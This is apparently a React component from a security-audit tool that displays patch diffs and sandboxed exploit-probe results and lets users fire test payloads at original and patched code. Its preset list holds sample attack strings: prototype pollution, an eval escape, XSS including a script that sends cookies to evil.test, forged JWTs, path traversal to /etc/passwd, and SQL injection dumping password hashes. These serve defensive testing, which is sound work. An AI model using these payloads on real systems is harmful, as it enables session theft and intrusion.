"use client";

import React, { useEffect, useMemo, useState } from "react";
import { diffLines } from "diff";
import {
  CheckCircle2,
  XCircle,
  ShieldCheck,
  Skull,
  FileDiff,
  Code2,
  Copy,
  Check,
  RotateCcw,
  Columns2,
  FlaskConical,
  Play,
  Loader2,
  Flame,
} from "lucide-react";
import { SandboxProbeResult, SourceFileInput, VerificationRound } from "@/lib/types";

interface PatchDiffViewerProps {
  rounds: VerificationRound[];
  originalFiles?: SourceFileInput[];
}

interface SplitRow {
  leftLine?: number;
  leftText: string;
  leftType: "context" | "removed" | "empty";
  rightLine?: number;
  rightText: string;
  rightType: "context" | "added" | "empty";
}

function buildSplitRows(originalText: string, patchedText: string): SplitRow[] {
  const changes = diffLines(originalText, patchedText);
  const rows: SplitRow[] = [];
  let leftNum = 1;
  let rightNum = 1;

  for (let i = 0; i < changes.length; i++) {
    const part = changes[i];
    const lines = part.value.replace(/\n$/, "").split("\n");

    if (!part.added && !part.removed) {
      for (const line of lines) {
        rows.push({
          leftLine: leftNum++,
          leftText: line,
          leftType: "context",
          rightLine: rightNum++,
          rightText: line,
          rightType: "context",
        });
      }
      continue;
    }

    if (part.removed) {
      const next = changes[i + 1];
      const addedLines = next && next.added ? next.value.replace(/\n$/, "").split("\n") : [];
      if (next && next.added) {
        i += 1;
      }
      const maxLen = Math.max(lines.length, addedLines.length);
      for (let k = 0; k < maxLen; k++) {
        const hasLeft = k < lines.length;
        const hasRight = k < addedLines.length;
        rows.push({
          leftLine: hasLeft ? leftNum++ : undefined,
          leftText: hasLeft ? lines[k] : "",
          leftType: hasLeft ? "removed" : "empty",
          rightLine: hasRight ? rightNum++ : undefined,
          rightText: hasRight ? addedLines[k] : "",
          rightType: hasRight ? "added" : "empty",
        });
      }
      continue;
    }

    if (part.added) {
      for (const line of lines) {
        rows.push({
          leftLine: undefined,
          leftText: "",
          leftType: "empty",
          rightLine: rightNum++,
          rightText: line,
          rightType: "added",
        });
      }
    }
  }

  return rows;
}

const PRESET_CUSTOM_PAYLOADS: Record<string, string[]> = {
  "PROBE-PROTO-POLLUTION": [
    '{"__proto__":{"polluted":"AEGIS_PWNED"}}',
    '{"__proto__":{"isAdmin":true}}',
    '{"constructor":{"prototype":{"role":"superadmin"}}}',
  ],
  "PROBE-DYNAMIC-EVAL-RCE": [
    'constructor.constructor("return 1337")()',
    '(() => 1337)()',
    'score + bonus * 2',
  ],
  "PROBE-XSS-INNERHTML": [
    "<img src=x onerror=alert('AEGIS_XSS')>",
    "<script>fetch('https://evil.test/?c='+document.cookie)</script>",
  ],
  "PROBE-JWT-UNSIGNED": [
    "eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJ1c2VySWQiOiJhdHRhY2tlciIsInJvbGUiOiJhZG1pbiJ9.forged",
    "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOiJyb290Iiwicm9sZSI6InN1cGVyYWRtaW4ifQ.bad_sig",
  ],
  "PROBE-PATH-TRAVERSAL": [
    "../../../etc/passwd",
    "../templates-evil/secret.txt",
    "invoice.html",
  ],
  "PROBE-SQL-INJECTION": [
    "' OR '1'='1--",
    "' UNION SELECT id, password_hash, 0, 'ok', '' FROM users--",
  ],
};

export function PatchDiffViewer({ rounds, originalFiles = [] }: PatchDiffViewerProps) {
  const [selectedRoundIdx, setSelectedRoundIdx] = useState(Math.max(0, rounds.length - 1));
  const [viewMode, setViewMode] = useState<"split" | "diff" | "full">("split");
  const [copiedFile, setCopiedFile] = useState<string | null>(null);

  // Interactive Red-Team Exploit Playground state
  const [selectedProbeId, setSelectedProbeId] = useState<string>("");
  const [customPayload, setCustomPayload] = useState<string>("");
  const [runningProbe, setRunningProbe] = useState(false);
  const [customResult, setCustomResult] = useState<SandboxProbeResult | null>(null);
  const [customError, setCustomError] = useState<string | null>(null);

  useEffect(() => {
    if (rounds.length > 0) {
      setSelectedRoundIdx(rounds.length - 1);
    }
  }, [rounds.length]);

  const safeIdx = Math.min(selectedRoundIdx, Math.max(0, rounds.length - 1));
  const current = rounds[safeIdx];
  const probes = useMemo(() => current?.deterministicGate.sandboxProbes ?? [], [current]);

  useEffect(() => {
    if (probes.length > 0 && !probes.some((p) => p.probeId === selectedProbeId)) {
      setSelectedProbeId(probes[0].probeId);
      setCustomPayload(probes[0].payload);
      setCustomResult(null);
      setCustomError(null);
    }
  }, [probes, selectedProbeId]);

  if (rounds.length === 0 || !current) {
    return (
      <div className="rounded-md border border-dashed border-carbon-700 bg-carbon-950/60 p-8 text-center text-xs text-slate-400">
        No patch synthesis rounds recorded yet. Launch a Full Multi-Agent Audit to synthesize and adversarially verify
        code remediations.
      </div>
    );
  }

  const origByFilename = new Map(originalFiles.map((f) => [f.filename, f.content]));

  const handleCopy = async (key: string, text: string) => {
    await navigator.clipboard.writeText(text);
    setCopiedFile(key);
    setTimeout(() => setCopiedFile(null), 1800);
  };

  const handleFireCustomExploit = async () => {
    if (!selectedProbeId || !customPayload.trim() || originalFiles.length === 0) return;
    setRunningProbe(true);
    setCustomError(null);
    try {
      const res = await fetch("/api/verify-exploit", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          originalFiles: originalFiles.map((f) => ({
            filename: f.filename,
            language: f.language,
            content: f.content,
          })),
          patchedFiles: current.patchedFiles,
          probeId: selectedProbeId,
          customPayload: customPayload.trim(),
        }),
      });
      const data = await res.json();
      if (!res.ok) {
        throw new Error(data.error || `HTTP ${res.status}`);
      }
      setCustomResult(data.result as SandboxProbeResult);
    } catch (err) {
      setCustomError(err instanceof Error ? err.message : "Failed to run custom exploit probe.");
    } finally {
      setRunningProbe(false);
    }
  };

  const selfCorrected = rounds.length > 1 && !rounds[0].accepted && rounds[rounds.length - 1].accepted;
  const activePayloadPresets = PRESET_CUSTOM_PAYLOADS[selectedProbeId] || [];

  return (
    <div className="space-y-4">
      {selfCorrected && (
        <div className="flex flex-wrap items-center justify-between gap-2 rounded-md border border-emerald-500/45 bg-emerald-500/10 px-3.5 py-2.5 text-xs text-emerald-200">
          <div className="flex items-center gap-2 font-semibold">
            <RotateCcw className="h-4 w-4 shrink-0 text-emerald-400" />
            <span>
              Closed-Loop Self-Correction Converged: Round 1 rejected by AST/Sandbox/Critic &rarr; auto-refined and
              Dual-Verified PASS in Round {rounds.length}.
            </span>
          </div>
          <span className="font-mono text-[10px] text-emerald-300">Compare Round 1 vs Round {rounds.length}</span>
        </div>
      )}

      {/* Round Selector + 3-Way View Toggle */}
      <div className="flex flex-wrap items-center justify-between gap-2">
        <div className="flex flex-wrap items-center gap-2">
          {rounds.map((r, idx) => (
            <button
              key={r.round}
              type="button"
              onClick={() => setSelectedRoundIdx(idx)}
              className={`flex min-h-[38px] cursor-pointer items-center gap-1.5 rounded-md border px-3 py-1.5 font-mono text-xs font-semibold transition sm:min-h-0 ${
                idx === safeIdx
                  ? "border-emerald-500/60 bg-emerald-500/15 text-emerald-200"
                  : "border-carbon-700 bg-carbon-950 text-slate-400 hover:border-carbon-600 hover:text-slate-200"
              }`}
            >
              <span>Round {r.round}</span>
              <span
                className={`rounded px-1.5 py-0.5 text-[10px] ${
                  r.accepted ? "bg-emerald-500/20 text-emerald-300" : "bg-rose-500/20 text-rose-300"
                }`}
              >
                {r.accepted ? "VERIFIED PASS" : "REJECTED"}
              </span>
            </button>
          ))}
        </div>

        <div className="flex flex-wrap items-center gap-1 rounded-md border border-carbon-700 bg-carbon-950 p-1">
          <button
            type="button"
            onClick={() => setViewMode("split")}
            className={`flex min-h-[36px] cursor-pointer items-center gap-1 rounded px-2.5 py-1 text-xs font-medium sm:min-h-0 ${
              viewMode === "split" ? "bg-carbon-800 text-emerald-300" : "text-slate-400 hover:text-slate-200"
            }`}
          >
            <Columns2 className="h-3.5 w-3.5" />
            Side-by-Side
          </button>
          <button
            type="button"
            onClick={() => setViewMode("diff")}
            className={`flex min-h-[36px] cursor-pointer items-center gap-1 rounded px-2.5 py-1 text-xs font-medium sm:min-h-0 ${
              viewMode === "diff" ? "bg-carbon-800 text-white" : "text-slate-400 hover:text-slate-200"
            }`}
          >
            <FileDiff className="h-3.5 w-3.5" />
            Unified Diff
          </button>
          <button
            type="button"
            onClick={() => setViewMode("full")}
            className={`flex min-h-[36px] cursor-pointer items-center gap-1 rounded px-2.5 py-1 text-xs font-medium sm:min-h-0 ${
              viewMode === "full" ? "bg-carbon-800 text-white" : "text-slate-400 hover:text-slate-200"
            }`}
          >
            <Code2 className="h-3.5 w-3.5" />
            Full Patched File
          </button>
        </div>
      </div>

      {/* Live Isolated VM Exploit Proof + Interactive Red-Team Playground */}
      {probes.length > 0 && (
        <div className="min-w-0 rounded-md border border-emerald-500/35 bg-carbon-950 p-3.5">
          <div className="mb-3 flex flex-wrap items-center justify-between gap-2">
            <div className="flex items-center gap-2 text-xs font-semibold text-slate-100">
              <FlaskConical className="h-4 w-4 text-emerald-400" />
              <span>Isolated Node VM Exploit Proof (Real Before vs. After Execution)</span>
            </div>
            <span className="rounded border border-emerald-500/40 bg-emerald-500/15 px-2 py-0.5 font-mono text-[10px] font-bold text-emerald-300">
              {probes.filter((p) => p.neutralized).length}/{probes.length} EXPLOITS NEUTRALIZED
            </span>
          </div>

          <div className="space-y-2">
            {probes.map((probe) => (
              <div
                key={probe.probeId}
                className="rounded border border-carbon-700/90 bg-carbon-900 p-2.5 text-xs"
              >
                <div className="mb-1.5 flex flex-wrap items-center justify-between gap-2">
                  <div className="flex flex-wrap items-center gap-1.5">
                    <span className="rounded border border-carbon-600 bg-carbon-850 px-1.5 py-0.5 font-mono text-[10px] font-semibold text-emerald-300">
                      {probe.cweId}
                    </span>
                    <span className="font-semibold text-slate-100">{probe.title}</span>
                    <span className="font-mono text-[10px] text-slate-500">{probe.filename}</span>
                  </div>
                  <div className="flex items-center gap-1.5 font-mono text-[10px] font-bold">
                    <span
                      className={`rounded px-1.5 py-0.5 ${
                        probe.originalExploited
                          ? "border border-rose-500/40 bg-rose-500/15 text-rose-300"
                          : "border border-carbon-600 bg-carbon-800 text-slate-400"
                      }`}
                    >
                      BEFORE: {probe.originalExploited ? "EXPLOITED" : "SAFE"}
                    </span>
                    <span className="text-slate-500">&rarr;</span>
                    <span
                      className={`rounded px-1.5 py-0.5 ${
                        probe.neutralized
                          ? "border border-emerald-500/40 bg-emerald-500/15 text-emerald-300"
                          : "border border-rose-500/40 bg-rose-500/15 text-rose-300"
                      }`}
                    >
                      AFTER: {probe.neutralized ? "NEUTRALIZED" : "STILL VULNERABLE"}
                    </span>
                    <span className="text-slate-500">{probe.durationMs}ms</span>
                  </div>
                </div>

                <div className="grid gap-2 md:grid-cols-2">
                  <div className="rounded border border-rose-500/20 bg-rose-950/15 px-2.5 py-1.5">
                    <div className="font-mono text-[9px] font-semibold uppercase text-rose-400">
                      Original PR Runtime Trace
                    </div>
                    <div className="mt-0.5 break-words font-mono text-[10.5px] text-rose-100">
                      {probe.originalEvidence}
                    </div>
                  </div>
                  <div className="rounded border border-emerald-500/25 bg-emerald-950/15 px-2.5 py-1.5">
                    <div className="font-mono text-[9px] font-semibold uppercase text-emerald-400">
                      Patched PR Runtime Trace
                    </div>
                    <div className="mt-0.5 break-words font-mono text-[10.5px] text-emerald-100">
                      {probe.patchedEvidence}
                    </div>
                  </div>
                </div>
              </div>
            ))}
          </div>

          {/* Interactive Judge Red-Team Exploit Playground */}
          {originalFiles.length > 0 && (
            <div className="mt-3 rounded-md border border-carbon-700 bg-carbon-900/90 p-3">
              <div className="mb-2 flex flex-wrap items-center justify-between gap-2">
                <div className="flex items-center gap-1.5 text-xs font-semibold text-amber-300">
                  <Flame className="h-3.5 w-3.5" />
                  Interactive Red-Team Playground — Test Your Own Attack Payload
                </div>
                <span className="font-mono text-[10px] text-slate-500">POST /api/verify-exploit · isolated VM</span>
              </div>

              <div className="grid gap-2 md:grid-cols-[220px_minmax(0,1fr)_auto]">
                <select
                  value={selectedProbeId}
                  onChange={(e) => {
                    const nextId = e.target.value;
                    setSelectedProbeId(nextId);
                    const match = probes.find((p) => p.probeId === nextId);
                    if (match) setCustomPayload(match.payload);
                    setCustomResult(null);
                  }}
                  className="min-h-[38px] rounded-md border border-carbon-600 bg-carbon-950 px-2.5 py-1.5 font-mono text-[11px] text-slate-200 focus:border-emerald-500 focus:outline-none sm:min-h-0"
                >
                  {probes.map((p) => (
                    <option key={p.probeId} value={p.probeId}>
                      {p.cweId} · {p.probeId.replace("PROBE-", "")}
                    </option>
                  ))}
                </select>

                <input
                  type="text"
                  value={customPayload}
                  onChange={(e) => setCustomPayload(e.target.value)}
                  placeholder="Enter custom exploit payload to fire against original vs. patched..."
                  className="min-h-[38px] min-w-0 rounded-md border border-carbon-600 bg-carbon-950 px-2.5 py-1.5 font-mono text-[11px] text-slate-100 placeholder:text-slate-500 focus:border-emerald-500 focus:outline-none sm:min-h-0"
                />

                <button
                  type="button"
                  disabled={runningProbe || !customPayload.trim()}
                  onClick={handleFireCustomExploit}
                  className="flex min-h-[38px] cursor-pointer items-center justify-center gap-1.5 rounded-md bg-amber-400 px-3.5 py-1.5 text-xs font-bold text-carbon-950 transition hover:bg-amber-300 disabled:cursor-not-allowed disabled:opacity-50 sm:min-h-0"
                >
                  {runningProbe ? <Loader2 className="h-3.5 w-3.5 animate-spin" /> : <Play className="h-3.5 w-3.5 fill-current" />}
                  Fire Exploit
                </button>
              </div>

              {activePayloadPresets.length > 0 && (
                <div className="mt-2 flex flex-wrap items-center gap-1.5">
                  <span className="font-mono text-[10px] text-slate-500">Quick payloads:</span>
                  {activePayloadPresets.map((preset) => (
                    <button
                      key={preset}
                      type="button"
                      onClick={() => setCustomPayload(preset)}
                      className="cursor-pointer rounded border border-carbon-700 bg-carbon-950 px-2 py-0.5 font-mono text-[10px] text-slate-300 transition hover:border-amber-400/50 hover:text-amber-200"
                    >
                      {preset.length > 42 ? `${preset.slice(0, 42)}...` : preset}
                    </button>
                  ))}
                </div>
              )}

              {customError && (
                <div className="mt-2 rounded border border-rose-500/40 bg-rose-950/30 px-2.5 py-1.5 font-mono text-[11px] text-rose-200">
                  {customError}
                </div>
              )}

              {customResult && (
                <div className="mt-2.5 rounded border border-carbon-600 bg-carbon-950 p-2.5 font-mono text-[11px]">
                  <div className="mb-1.5 flex flex-wrap items-center justify-between gap-2">
                    <span className="text-slate-300">
                      Live Custom Payload Result ({customResult.durationMs}ms)
                    </span>
                    <div className="flex items-center gap-1.5 text-[10px] font-bold">
                      <span
                        className={
                          customResult.originalExploited
                            ? "rounded bg-rose-500/20 px-1.5 py-0.5 text-rose-300"
                            : "rounded bg-carbon-800 px-1.5 py-0.5 text-slate-400"
                        }
                      >
                        ORIGINAL: {customResult.originalExploited ? "EXPLOITED" : "NOT EXPLOITED"}
                      </span>
                      <span className="text-slate-500">&rarr;</span>
                      <span
                        className={
                          customResult.neutralized
                            ? "rounded bg-emerald-500/20 px-1.5 py-0.5 text-emerald-300"
                            : "rounded bg-rose-500/20 px-1.5 py-0.5 text-rose-300"
                        }
                      >
                        PATCHED: {customResult.neutralized ? "BLOCKED / SAFE" : "BYPASSED"}
                      </span>
                    </div>
                  </div>
                  <div className="grid gap-2 md:grid-cols-2 text-[10.5px]">
                    <div className="break-words text-rose-200">Orig: {customResult.originalEvidence}</div>
                    <div className="break-words text-emerald-200">Patched: {customResult.patchedEvidence}</div>
                  </div>
                </div>
              )}
            </div>
          )}
        </div>
      )}

      {/* Dual Verification Proof Grid */}
      <div className="grid gap-3 lg:grid-cols-2">
        {/* Deterministic Gate */}
        <div className="min-w-0 rounded-md border border-carbon-700 bg-carbon-950 p-3.5">
          <div className="mb-2.5 flex flex-wrap items-center justify-between gap-2">
            <div className="flex items-center gap-1.5 text-xs font-semibold text-slate-100">
              <ShieldCheck className="h-4 w-4 text-emerald-400" />
              TypeScript AST &amp; Deterministic Gate
            </div>
            <span
              className={`rounded border px-2 py-0.5 font-mono text-[10px] font-bold ${
                current.deterministicGate.passed
                  ? "border-emerald-500/40 bg-emerald-500/15 text-emerald-300"
                  : "border-rose-500/40 bg-rose-500/15 text-rose-300"
              }`}
            >
              {current.deterministicGate.passed ? "ALL GATES PASSED" : "GATE VIOLATION"}
            </span>
          </div>
          <div className="space-y-2">
            {current.deterministicGate.checks.map((chk, i) => (
              <div
                key={`${chk.name}-${i}`}
                className="flex items-start gap-2 rounded border border-carbon-700/80 bg-carbon-900 p-2 text-xs"
              >
                {chk.passed ? (
                  <CheckCircle2 className="mt-0.5 h-3.5 w-3.5 shrink-0 text-emerald-400" />
                ) : (
                  <XCircle className="mt-0.5 h-3.5 w-3.5 shrink-0 text-rose-400" />
                )}
                <div className="min-w-0">
                  <div className="font-medium text-slate-200">
                    {chk.name}
                    {chk.filename ? (
                      <span className="ml-1.5 font-mono text-[10px] text-slate-500">{chk.filename}</span>
                    ) : null}
                  </div>
                  <div className="break-words text-[11px] text-slate-400">{chk.detail}</div>
                </div>
              </div>
            ))}
          </div>
        </div>

        {/* Adversarial Critic */}
        <div className="min-w-0 rounded-md border border-carbon-700 bg-carbon-950 p-3.5">
          <div className="mb-2.5 flex flex-wrap items-center justify-between gap-2">
            <div className="flex items-center gap-1.5 text-xs font-semibold text-slate-100">
              <Skull className="h-4 w-4 text-amber-400" />
              Adversarial Critic Red-Team Test
            </div>
            {current.adversarialCritic && (
              <span
                className={`rounded border px-2 py-0.5 font-mono text-[10px] font-bold ${
                  current.adversarialCritic.verdict === "PASS"
                    ? "border-emerald-500/40 bg-emerald-500/15 text-emerald-300"
                    : "border-rose-500/40 bg-rose-500/15 text-rose-300"
                }`}
              >
                {current.adversarialCritic.verdict} · {current.adversarialCritic.overallScore}/100
              </span>
            )}
          </div>

          {current.adversarialCritic ? (
            <div className="space-y-2">
              <p className="text-xs leading-relaxed text-slate-300">{current.adversarialCritic.summary}</p>
              {current.adversarialCritic.bypassAttempts.map((b, i) => (
                <div
                  key={`${b.targetFindingId}-${i}`}
                  className="rounded border border-carbon-700/80 bg-carbon-900 p-2 text-xs"
                >
                  <div className="mb-1 flex flex-wrap items-center justify-between gap-2">
                    <span className="font-mono text-[10px] font-semibold text-slate-300">
                      Target: {b.targetFindingId}
                    </span>
                    <span
                      className={`rounded px-1.5 py-0.5 font-mono text-[10px] font-bold ${
                        b.bypassSucceeded
                          ? "bg-rose-500/20 text-rose-300"
                          : "bg-emerald-500/15 text-emerald-300"
                      }`}
                    >
                      {b.bypassSucceeded ? "BYPASS SUCCEEDED" : "ATTACK BLOCKED"}
                    </span>
                  </div>
                  <div className="break-words font-mono text-[11px] text-amber-200">{b.attackVector}</div>
                  <div className="mt-1 text-[11px] text-slate-400">{b.reasoning}</div>
                </div>
              ))}
            </div>
          ) : (
            <p className="text-xs text-slate-400">No adversarial critic evaluation recorded.</p>
          )}
        </div>
      </div>

      {/* Side-by-Side Split Diff, Unified Diff, or Full Patched Files */}
      <div className="space-y-3">
        {viewMode === "split" &&
          current.patchedFiles.map((pf) => {
            const origText = origByFilename.get(pf.filename) ?? "";
            const rows = buildSplitRows(origText, pf.patchedContent);
            return (
              <div key={pf.filename} className="min-w-0 overflow-hidden rounded-md border border-carbon-700 bg-carbon-950">
                <div className="flex flex-wrap items-center justify-between gap-2 border-b border-carbon-700 bg-carbon-850 px-3.5 py-2">
                  <div className="flex flex-wrap items-center gap-2">
                    <span className="font-mono text-xs font-semibold text-slate-200">{pf.filename}</span>
                    <span className="rounded border border-rose-500/30 bg-rose-500/10 px-1.5 py-0.5 font-mono text-[9px] text-rose-300">
                      ORIGINAL
                    </span>
                    <span className="text-slate-500">&rarr;</span>
                    <span className="rounded border border-emerald-500/30 bg-emerald-500/10 px-1.5 py-0.5 font-mono text-[9px] text-emerald-300">
                      VERIFIED PATCH
                    </span>
                  </div>
                  <button
                    type="button"
                    onClick={() => handleCopy(pf.filename, pf.patchedContent)}
                    className="flex cursor-pointer items-center gap-1 rounded border border-carbon-600 px-2 py-1 text-[11px] text-slate-300 hover:bg-carbon-800"
                  >
                    {copiedFile === pf.filename ? (
                      <Check className="h-3 w-3 text-emerald-400" />
                    ) : (
                      <Copy className="h-3 w-3" />
                    )}
                    {copiedFile === pf.filename ? "Copied" : "Copy Patched"}
                  </button>
                </div>

                <div className="max-h-[460px] overflow-auto font-mono text-[10.5px] leading-relaxed">
                  <div className="min-w-0">
                    {rows.map((row, idx) => (
                      <div
                        key={idx}
                        className="grid grid-cols-1 divide-y divide-carbon-800/60 border-b border-carbon-900/60 md:grid-cols-2 md:divide-x md:divide-y-0"
                      >
                        <div
                          className={`flex min-w-0 gap-2 overflow-hidden px-2 py-0.5 ${
                            row.leftType === "removed"
                              ? "bg-rose-500/15 text-rose-200"
                              : row.leftType === "empty"
                                ? "bg-carbon-900/40 text-slate-600"
                                : "text-slate-400"
                          }`}
                        >
                          <span className="w-6 shrink-0 select-none text-right text-slate-600">
                            {row.leftLine ?? ""}
                          </span>
                          <span className="w-3 shrink-0 select-none text-rose-400">
                            {row.leftType === "removed" ? "-" : " "}
                          </span>
                          <span className="min-w-0 flex-1 whitespace-pre-wrap break-all">{row.leftText || " "}</span>
                        </div>
                        <div
                          className={`flex min-w-0 gap-2 overflow-hidden px-2 py-0.5 ${
                            row.rightType === "added"
                              ? "bg-emerald-500/15 text-emerald-200"
                              : row.rightType === "empty"
                                ? "bg-carbon-900/40 text-slate-600"
                                : "text-slate-300"
                          }`}
                        >
                          <span className="w-6 shrink-0 select-none text-right text-slate-600">
                            {row.rightLine ?? ""}
                          </span>
                          <span className="w-3 shrink-0 select-none text-emerald-400">
                            {row.rightType === "added" ? "+" : " "}
                          </span>
                          <span className="min-w-0 flex-1 whitespace-pre-wrap break-all">{row.rightText || " "}</span>
                        </div>
                      </div>
                    ))}
                  </div>
                </div>
              </div>
            );
          })}

        {viewMode === "diff" &&
          current.unifiedDiffs.map((d) => (
            <div key={d.filename} className="min-w-0 overflow-hidden rounded-md border border-carbon-700 bg-carbon-950">
              <div className="flex flex-wrap items-center justify-between gap-2 border-b border-carbon-700 bg-carbon-850 px-3.5 py-2">
                <span className="font-mono text-xs font-semibold text-slate-200">{d.filename}</span>
                <button
                  type="button"
                  onClick={() => handleCopy(d.filename, d.unifiedDiff)}
                  className="flex cursor-pointer items-center gap-1 rounded border border-carbon-600 px-2 py-1 text-[11px] text-slate-300 hover:bg-carbon-800"
                >
                  {copiedFile === d.filename ? (
                    <Check className="h-3 w-3 text-emerald-400" />
                  ) : (
                    <Copy className="h-3 w-3" />
                  )}
                  {copiedFile === d.filename ? "Copied" : "Copy Diff"}
                </button>
              </div>
              <div className="max-h-[440px] overflow-auto p-3 font-mono text-[11px] leading-relaxed">
                {d.unifiedDiff.split("\n").map((line, idx) => {
                  let cls = "text-slate-300";
                  if (line.startsWith("+") && !line.startsWith("+++")) {
                    cls = "bg-emerald-500/15 text-emerald-200";
                  } else if (line.startsWith("-") && !line.startsWith("---")) {
                    cls = "bg-rose-500/15 text-rose-200";
                  } else if (line.startsWith("@@")) {
                    cls = "bg-carbon-800 text-amber-300";
                  } else if (line.startsWith("---") || line.startsWith("+++")) {
                    cls = "text-slate-500";
                  }
                  return (
                    <div key={idx} className={`whitespace-pre px-2 ${cls}`}>
                      {line || " "}
                    </div>
                  );
                })}
              </div>
            </div>
          ))}

        {viewMode === "full" &&
          current.patchedFiles.map((pf) => (
            <div key={pf.filename} className="min-w-0 overflow-hidden rounded-md border border-carbon-700 bg-carbon-950">
              <div className="flex flex-wrap items-center justify-between gap-2 border-b border-carbon-700 bg-carbon-850 px-3.5 py-2">
                <div>
                  <span className="font-mono text-xs font-semibold text-slate-200">{pf.filename}</span>
                  <span className="ml-2 text-[11px] text-slate-400">— {pf.rationale}</span>
                </div>
                <button
                  type="button"
                  onClick={() => handleCopy(pf.filename, pf.patchedContent)}
                  className="flex cursor-pointer items-center gap-1 rounded border border-carbon-600 px-2 py-1 text-[11px] text-slate-300 hover:bg-carbon-800"
                >
                  {copiedFile === pf.filename ? (
                    <Check className="h-3 w-3 text-emerald-400" />
                  ) : (
                    <Copy className="h-3 w-3" />
                  )}
                  {copiedFile === pf.filename ? "Copied" : "Copy File"}
                </button>
              </div>
              <pre className="max-h-[440px] overflow-auto p-3.5 font-mono text-[11px] leading-relaxed text-slate-200">
                {pf.patchedContent}
              </pre>
            </div>
          ))}
      </div>
    </div>
  );
}
